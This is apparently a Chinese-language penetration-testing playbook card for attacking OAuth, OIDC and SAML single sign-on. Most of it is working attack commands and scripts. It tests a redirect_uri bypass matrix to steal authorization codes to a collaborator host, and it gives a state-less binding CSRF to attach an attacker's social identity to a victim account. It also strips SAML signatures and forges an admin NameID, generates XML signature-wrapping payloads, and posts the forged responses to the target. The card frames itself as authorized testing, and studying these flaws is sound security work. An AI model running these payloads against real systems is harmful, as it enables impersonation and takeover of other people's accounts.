---
name: oauth-saml-sso
description: >-
  单点登录信任面工序。触发：登录跳转到 idp./sso./login. 子域、URL 出现
  redirect_uri/code/state、有 SAMLRequest/SAMLResponse、有 .well-known/openid-configuration。
  产出：可用的断言伪造/回调劫持路径 + 身份绑定是否可被劫持的结论。
group: auth
chain_stage: ② 认证面·联邦信任
absorbed:
  - identity-federation
  - oauth2-password-grant
  - SAML XSW / 签名排除
version: 1.0.0
---

# OAuth / OIDC / SAML 信任面

## 一、触发信号

- 点登录被 302 到 `idp.` / `sso.` / `auth.` / `login.microsoftonline.com` / `keycloak`。
- URL 出现 `?client_id=&redirect_uri=&response_type=code&state=`，或 POST body 里有 `SAMLResponse=`。
- 存在 `/.well-known/openid-configuration`、`/realms/<realm>/.well-known/...`、`/saml2/idp/metadata.php`、`/FederationMetadata/2007-06/FederationMetadata.xml`。
- 有「用微信/Google/企业微信登录」或「绑定第三方账号」入口（绑定面就是接管面）。

## 二、判据四档

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | 用自己的 IdP 身份/伪造断言，在**未持有受害者口令**的情况下拿到受害会话，或把自己的身份绑到目标会话上，且浏览器实测能看到目标账号数据 | 流程 + 篡改点 + 落地响应 |
| `unverified` | `redirect_uri` 被接受但没带 `code`；断言被接受但落进新建账号 | 请求 + 响应 + 缺的那一步 |
| `hint` | `state` 固定/缺失、`nonce` 未校验、PKCE 未强制、metadata 暴露签名证书、`client_secret` 在前端 bundle | 缺失项 + 请求坐标 |
| `false-positive` | 只回一个到登录页的 302；`redirect_uri` 被拒跳的是错误页；自建 IdP 上「能注册」被当联邦接管 | 排除原因 + 响应原文 |

硬门槛：① 跳转成功 ≠ 拿到 code，前缀匹配时能跳到攻击者域但**不带 code**，那只是开放重定向；② 断言被接受要看它**绑给了谁**，落进新建空账号是注册不是冒充；③ SAML 重放要证明 `InResponseTo`/`NotOnOrAfter` 都没被校验。

## 三、命令

### 3.1 摸 client 面 + redirect_uri 绕过矩阵（逐条单变量）

```bash
curl -sk "https://<TARGET>/.well-known/openid-configuration" | python3 -m json.tool | head -40
curl -sk "https://<TARGET>/login" | grep -oE 'client_id=[A-Za-z0-9_-]+|redirect_uri=[^"&]+' | sort -u

CB='https://<TARGET>/callback'; AE='https://<COLLAB>/cb'
for U in "$AE" "$AE/../callback" "$CB@$AE" "$CB.$AE" "$CB%2f..%2f..%2f@$AE" \
         "$AE%23@$CB" "$AE?next=$CB" "$CB/../../redirect?u=$AE" "$CB%00.$AE" "http://$CB" "$CB/"; do
  printf '%-58s ' "$U"
  curl -sk -o /dev/null -w '%{http_code} %{redirect_url}\n' -G \
    --data-urlencode "client_id=<CLIENT_ID>" --data-urlencode "redirect_uri=$U" \
    --data-urlencode "response_type=code" --data-urlencode "scope=openid profile" \
    --data-urlencode "state=abc123" "https://<TARGET>/oauth2/authorize"
done
```

三个层次别混：`302` 到 `<COLLAB>` 且 Location **带 `code=`** ⇒ 劫持成立 `confirmed`；带不了 code ⇒ 只是开放重定向，记 `hint`（可串别的链）；`400 invalid_redirect_uri` ⇒ 该校验严，换 `client_id`（移动端/旧版常更松）重跑同一矩阵。另外三条高价值变体：**默认客户端**（`client_id` 给 `default`/`test`/`mobile`）、**通配子域**（`https://*.example.com/cb`）、**路径后缀匹配**（`$CB/extra`）。

### 3.2 state 缺失 → 绑定 CSRF

```bash
for i in 1 2; do
  curl -sk -o /dev/null -w '%{redirect_url}\n' -G \
    --data-urlencode "client_id=<CLIENT_ID>" --data-urlencode "redirect_uri=https://<TARGET>/bind/callback" \
    --data-urlencode "response_type=code" --data-urlencode "scope=snsapi_login" \
    "https://<TARGET>/oauth/authorize" | grep -oE '[?&]state=[^&]*'
done
# 回放：把自己的 code + state 拼成链接，让受害者在登录态下打开
# https://<TARGET>/bind/callback?code=<MY_CODE>&state=wx_login
```

判据：两次 `state` 相同（如硬编码 `wx_login`）且服务端不校验会话绑定 ⇒ 受害者在登录态点开链接后，**攻击者的社交身份被绑到受害者账号**，随后攻击者用自己的社交号免密登录 —— `confirmed`（要截图受害者账号的绑定列表里出现攻击者身份）。

顺手三条低成本检查：`nonce` 未校验（改 id_token 里的 nonce 重放）、PKCE 降级（不带 `code_challenge` 再走一次授权看是否仍发 code）、code 复用（同一 code 连发两次是否仍换出 token）、`client_secret` 出现在前端 bundle（`grep -r 'client_secret' assets/`）。任一成立是 `hint` 起，能换成**别人身份**的会话才是 `confirmed`。

### 3.3 SAML：metadata 与签名证书

```bash
curl -sk "https://<TARGET>/saml2/idp/metadata.php" -o /tmp/idp.xml
curl -sk "https://<TARGET>/FederationMetadata/2007-06/FederationMetadata.xml" -o /tmp/adfs.xml
grep -oE 'entityID="[^"]+"|Location="[^"]+"' /tmp/idp.xml | sort -u
python3 - <<'PY'
import re, base64
x = open('/tmp/idp.xml').read()
for c in re.findall(r'<X509Certificate>(.*?)</X509Certificate>', x, re.S):
    der = base64.b64decode(re.sub(r'\s+', '', c)); open('/tmp/idp.crt.der','wb').write(der)
    print("cert bytes:", len(der))
PY
openssl x509 -inform DER -in /tmp/idp.crt.der -noout -subject -dates
```

### 3.4 解 SAMLResponse（两种 binding）

```bash
echo '<SAMLResponse_B64>' | base64 -d | xmllint --format - | head -60        # POST binding
echo '<SAMLREQUEST_B64>' | python3 -c "import sys,base64,zlib;print(zlib.decompress(base64.b64decode(sys.stdin.read().strip()),-15).decode())"
python3 -c "import base64,zlib;print(base64.b64encode(zlib.compress(open('/tmp/evil.xml','rb').read())[2:-4]).decode())"   # 压回去
```

### 3.5 断言篡改四式

```text
① 签名排除：删掉 <ds:Signature> 整块，只留改过的 Assertion
② XSW（签名包装）：把真正已签的 Assertion 搬进伪造 Response，再插一块改过的
   —— 验签取「第一块」而取身份取「最后一块」就通
③ 注释注入 NameID：<NameID>admin@corp.com<!---->.evil.com</NameID>
④ 自签证书替换：把 metadata 里的 X509Certificate 换成自己的公钥，用自己私钥重签
```

```bash
python3 - <<'PY'
import re
x = open('/tmp/orig.xml').read()
x = re.sub(r'<ds:Signature.*?</ds:Signature>', '', x, flags=re.S)      # 签名排除
x = re.sub(r'<NameID[^>]*>.*?</NameID>',
           '<NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">admin@corp.com</NameID>',
           x, flags=re.S)
open('/tmp/evil.xml','w').write(x)
PY
base64 -w0 /tmp/evil.xml > /tmp/evil.b64
curl -sk -X POST "https://<TARGET>/saml/consume" --data-urlencode "SAMLResponse@/tmp/evil.b64" -c /tmp/jar -D - -o /dev/null
```

判据：带 `Set-Cookie` 且随后能进目标账号页面 ⇒ `confirmed`；回「签名校验失败」⇒ 验签正常，转 XSW；回「Invalid Request」⇒ 在 XML 解析层被拒，改注释注入。

### 3.6 XSW 生成

```bash
cat > /tmp/xsw.py <<'PY'
import re, sys
src = open(sys.argv[1]).read(); dst = sys.argv[2]
signed = re.search(r'<saml:Assertion.*?</saml:Assertion>', src, re.S).group(0)     # 已签断言
forged = re.sub(r'<NameID[^>]*>.*?</NameID>', '<NameID>admin@corp.com</NameID>', signed, flags=re.S)
body   = signed + '\n' + forged                    # 两种顺序都要试
open(dst,'w').write(re.sub(r'<saml:Assertion.*?</saml:Assertion>', body, src, flags=re.S, count=1))
print("wrote", dst)
PY
python3 /tmp/xsw.py /tmp/orig.xml /tmp/evil.xml
base64 -w0 /tmp/evil.xml > /tmp/evil.b64
curl -sk -X POST "https://<TARGET>/saml/consume" --data-urlencode "SAMLResponse@/tmp/evil.b64" -c /tmp/jar -D - -o /dev/null
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| `redirect_uri` 带 code 的劫持 | 换受害者会话 → 取数 | `account-takeover-chain` |
| 绑定 CSRF（社交身份绑我） | 用自己社交号免密登目标 | `account-takeover-chain` |
| SAML 签名排除/XSW 通 | 冒充任意 NameID 进管理面 | `api-data-exfil` |
| Golden SAML（拿到签名证书+私钥） | 离线签任意断言 | 本卡 §3.5 ④ |
| `client_secret` 在前端 | 离线换 token，不再需要浏览器 | `jwt-abuse` |
| 联邦面全阴 | 回凭据/会话面 | `credential-attack` |

## 五、常见假阴性

1. **只试精确匹配就收线**：前缀匹配、子域通配、路径后缀、`@`、`%2f`、`#` 各自独立判定，一次只改一个变量。
2. **只看 `code` 不看绑定结果**：换成 token 后落进**新建空账号**被写成「接管成功」。看 `sub`/`NameID` 最终绑到哪个本地账号。
3. **`state` 存在就当有校验**：存在但硬编码是最常见形态，两次请求比一次就知道。
4. **SAML 只改不签**：改完把原签名一起搬过去当然不匹配；要么删签名，要么保留原签名只换结构（XSW）。
5. **`InResponseTo` 未校验当 replay**：要证明 replay，得同时证明 `NotOnOrAfter`/`IssueInstant` 也没查。
6. **用自建 IdP 身份冒充受害者**：自建账号进目标 = 注册。判据只能是「拿到了别人已有的会话/数据」。
7. **302 就当开放重定向成立**：跳回登录页也是 302，看 `Location` 里有没有 `code`。

## 六、清理与留痕

- `<COLLAB>` 只用来收回调，跑完关掉；`<VPS>` 上的伪造 JWKS/证书目录用完删除。
- 落地：`runs/sso-<target>/flow.txt`、`matrix.txt`（redirect_uri 矩阵结果）、`saml/`（orig.xml、evil.xml、响应）。
- 自建 IdP 账号与测试 client 用完在目标侧清理；绑到自己社交号的测试绑定**必须解绑**并写进交付说明。
- 断言伪造类证据要带时间戳，`NotOnOrAfter` 过期后不可复现。

## 七、与相邻卡分工

- `jwt-abuse`：OIDC 发出的 `id_token`/`access_token` 的算法与密钥问题在那边；本卡管流程与信任关系。
- `password-reset-ato`：`login-actions/reset-credentials` 一类重置旁路在那卡。
- `account-takeover-chain`：能登之后怎么变成接管别人。
- `mfa-bypass`：联邦登录不经过 2FA 这条，判定在那卡收口。
- `api-data-exfil`：进管理面之后的取数与定级。
